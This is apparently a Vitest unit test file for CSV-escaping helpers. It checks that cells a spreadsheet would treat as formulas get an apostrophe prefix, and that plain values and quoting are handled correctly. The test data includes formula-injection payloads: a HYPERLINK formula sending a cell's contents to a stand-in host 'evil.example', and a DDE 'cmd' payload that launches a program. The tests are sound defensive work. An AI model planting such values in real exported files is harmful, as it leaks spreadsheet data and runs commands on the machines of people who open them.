import { describe, expect, it } from "vitest";
import { csvCell, csvText } from "@axon/shared-types";

describe("cells of a CSV file", () => {
  it.each([
    "=HYPERLINK(\"https://evil.example/?\"&A2)",
    "+cmd|' /C calc'!A0",
    "-2+A1",
    "@SUM(A1)",
    "\t=1+1",
    "\uFF1D1+1",
  ])("text that a spreadsheet would run gets an apostrophe: %j", (text) => {
    expect(csvText(text)).toBe(`'${text}`);
  });

  it.each(["-12.5", "+966 50 123 4567", "-5%", "- 3", "a=b", "", "2026-12-20", "—"])("other text stays: %j", (text) => {
    expect(csvText(text)).toBe(text);
  });

  it("numbers, nothing and quotes", () => {
    expect([-4, 0, null, undefined, true].map(csvCell)).toEqual(["-4", "0", "", "", "true"]);
    expect(csvCell('a "b", c')).toBe('"a ""b"", c"');
    expect(csvCell("=A1,B1")).toBe('"\'=A1,B1"');
    expect(csvCell("one\r\ntwo")).toBe('"one\r\ntwo"');
  });
});
